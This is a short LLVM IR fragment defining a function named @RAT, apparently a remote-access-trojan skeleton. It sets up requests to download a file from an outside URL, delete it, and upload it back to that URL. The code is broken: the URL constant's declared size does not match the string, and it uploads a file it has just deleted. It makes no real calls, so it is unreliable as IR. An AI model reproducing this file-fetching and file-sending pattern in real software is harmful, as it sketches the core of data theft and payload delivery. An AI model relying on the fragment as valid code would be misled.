%DownloadRequest = type { ptr, ptr }
%DeleteRequest = type { ptr }
%UploadRequest = type { ptr, ptr }

@url = private constant [29 x i8] c"https://z-oleg.com/secur/virlist/vir1344.php"
@path = private constant [9 x i8] c"demo.bin\00"

define internal i32 @RAT() {
download_file:
  %download = alloca %DownloadRequest
  %source = getelementptr %DownloadRequest, ptr %download, i32 0, i32 0
  %destination = getelementptr %DownloadRequest, ptr %download, i32 0, i32 1
  store ptr @url, ptr %source
  store ptr @path, ptr %destination
  br label %delete_file

delete_file:
  %delete = alloca %DeleteRequest
  %target = getelementptr %DeleteRequest, ptr %delete, i32 0, i32 0
  store ptr @path, ptr %target
  br label %upload_file

upload_file:
  %upload = alloca %UploadRequest
  %local = getelementptr %UploadRequest, ptr %upload, i32 0, i32 0
  %remote = getelementptr %UploadRequest, ptr %upload, i32 0, i32 1
  store ptr @path, ptr %local
  store ptr @url, ptr %remote
  ret i32 0
}
